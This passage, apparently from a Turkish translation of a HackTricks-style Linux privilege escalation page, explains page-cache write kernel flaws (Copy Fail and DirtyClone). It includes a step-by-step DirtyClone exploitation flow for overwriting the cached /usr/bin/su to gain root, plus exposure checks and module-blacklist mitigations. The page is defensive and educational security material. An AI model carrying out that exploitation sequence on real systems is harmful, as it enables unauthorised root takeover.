- Alt sistemin **bunları yazılabilir çıktı olarak değerlendirmesini** sağlamak
- Bellekte küçük ve denetimli bir üzerine yazma işlemini tetiklemek

Herkese açık PoC, bellekte `/usr/bin/su` dosyasına yama uygulamak ve ardından dosyayı çalıştırmak için yinelenen **4 baytlık yazma** işlemleri kullandı.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>ESP / XFRM + netfilter TEE klonlama örnek yolu

DirtyClone (CVE-2026-43503), aynı **yalnızca sayfa önbelleğiyle root erişimi sağlayan yazma** örüntüsünün başka bir çeşidini gösterir; ancak bu kez hedef `AF_ALG` yerine **IPsec ESP şifre çözme** işlemidir.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

Önemli teknik, **meta veri aklama adımıdır**:

- `splice()`, **salt okunur, dosya destekli bir sayfa önbelleği sayfasını** ESP-in-UDP paketine yerleştirir
- Orijinal DirtyFrag azaltımı, `esp_input()` işlevinin **şifre çözmeden önce kopyalamasını** sağlamak için bu skb'yi `SKBFL_SHARED_FRAG` ile etiketledi
- netfilter `TEE`, paketi `nf_dup_ipv4()` -> `__pskb_copy_fclone()` aracılığıyla çoğaltır
- klon **aynı fiziksel sayfa önbelleği başvurusunu** korur ancak `SKBFL_SHARED_FRAG` bilgisini kaybeder
- Ardından `esp_input()`, klonun güvenli olduğunu varsayar ve dosya destekli sayfa üzerinde **yerinde `cbc(aes)` şifresini çözer**

Dolayısıyla inceleme açısından çıkarılacak ders CVE'den daha kapsamlıdır: Bir önlem, bir işlemin önce kopyalama gerektirip gerektirmediğine karar vermek için **skb/sayfa meta verilerine** dayanıyorsa, arka plandaki sayfayı koruyup meta verileri düşüren her **klonlama/kopyalama yolu** yazma ilkelini sessizce yeniden etkinleştirebilir.

Tipik istismar akışı:

1. özel bir ağ ad alanında **`CAP_NET_ADMIN` yetkisi edinmek için** `unshare(CLONE_NEWUSER | CLONE_NEWNET)` çağrılır
2. loopback arayüzünü etkinleştirin ve `mangle/OUTPUT` içinde bir **netfilter `TEE` kuralı** yükleyin
3. `NETLINK_XFRM` üzerinden **XFRM ESP taşıma SA'ları** yükleyin
4. hedefteki her 4 baytlık sözcüğü SA'nın `seq_hi` alanında kodlayın (DirtyFrag'in sözcük seçme numarası)
5. birleştirilmiş ESP-in-UDP paketini gönderin; böylece **TEE klonu** `esp_input()` işlevine ulaşır ve **yerinde** şifre çözme yapar
6. sayfa önbelleğindeki `/usr/bin/su` kopyası veya başka bir ayrıcalıklı yürütülebilir dosya saldırganın denetimindeki kodu içerene kadar yineleyin

İşleyiş açısından etki, `AF_ALG` örneğindekiyle aynıdır: diskteki dosya temiz kalır, ancak `execve()` **değiştirilmiş sayfa önbelleği baytlarını** kullanır ve root yetkisi verir.<sup>[[8]](#references)[[9]](#references)</sup>

Bu varyant için yararlı maruziyet kontrolleri:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

Saldırı yüzeyini kısa vadede azaltmak burada da belirli yola bağlıdır: `48f6a5356a33` içeren bir çekirdeğe yükseltmek klonlama yolunu düzeltir, `xt_TEE` otomatik yüklemesini engellemek **bayrak aklama adımını** ortadan kaldırır; `esp4` / `esp6` yüklemesini engellemekse **şifre çözme hedefini** ortadan kaldırır.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Maruziyet ve tehdit avcılığı

Bu tür bir hatadan şüpheleniyorsanız yalnızca disk bütünlüğü kontrollerine güvenmeyin. Ayrıca şunları doğrulayın:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Aşağıdaki yapılandırma değerleri, yüklenebilir bir arayüzü çekirdeğe yerleşik olandan ayırır; kripto derleme kuralları `CONFIG_CRYPTO_USER_API_AEAD` seçeneğini `algif_aead` ile eşler.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` modül olarak yüklenebilir/boşaltılabilir
- `CONFIG_CRYPTO_USER_API_AEAD=y`: arayüz çekirdeğe yerleşiktir
- setuid ikilileri iyi hedeflerdir; çünkü yalnızca sayfa önbelleğini yamamak, yerel bir erişimi root yetkisine yükseltmeye yetebilir

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>`algif_aead` yolu için saldırı yüzeyini azaltma

Güvenlik açığı bulunan arayüz yüklenebilir bir modül tarafından sağlanıyorsa:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Çekirdeğe derlenmişse, bazı açıklamalarda başlatma yolunun şu şekilde engellenmesi bildirildi:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Bu tür bir azaltım, diğer çekirdek LPE'leri için de akılda tutulmaya değerdir: İstismar belirli bir isteğe bağlı arayüze bağlıysa, bu arayüzü devre dışı bırakmak veya kara listeye almak, tam bir çekirdek yükseltmesi mümkün olmadan önce bile istismar yolunu kesebilir.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [HTB Bamboo – kullanıcı tarafından yazılabilir bir PaperCut dizinindeki root tarafından çalıştırılan betiğin ele geçirilmesi](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Copy Fail (CVE-2026-31431) SSS](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Openwall'ın CVE-2026-31431 için oss-security duyurusu](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Linux kararlı sürüm düzeltmesi: crypto: algif_aead - Yerinde çalışmaya geri dön](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — CVE-2026-31431 güvenlik duyurusu](https://copy.fail/)
- [7] [Theori / Xint teknik incelemesi](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [DirtyClone deposu / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: Linux LPE varyantı DirtyClone'un (CVE-2026-43503) incelenmesi ve istismar edilmesi](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Linux düzeltmesi: net: skb: `SKBFL_SHARED_FRAG` işaretini `__pskb_copy_fclone()` içinde koru (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Linux'taki önceki azaltım: bölünmüş UDP paketleri için `SKBFL_SHARED_FRAG` ayarla (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — Debian kılavuz sayfası](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Linux Çekirdeği belgeleri](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [MIME uygulama ilişkilendirmeleri](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Paylaşılan MIME bilgisi belirtimi](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Masaüstü girdisi belirtimi](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Kconfig dili](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Linux kripto Makefile'ı](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: Linux çekirdeği AF_ALG sayfa önbelleği güvenlik açığı](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB: Bağlantı](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — Linux kılavuz sayfası](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [systemd oluşturucu belgeleri](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Linux algılama mühendisliği: kalıcılık mekanizmaları](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: MakeSense](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
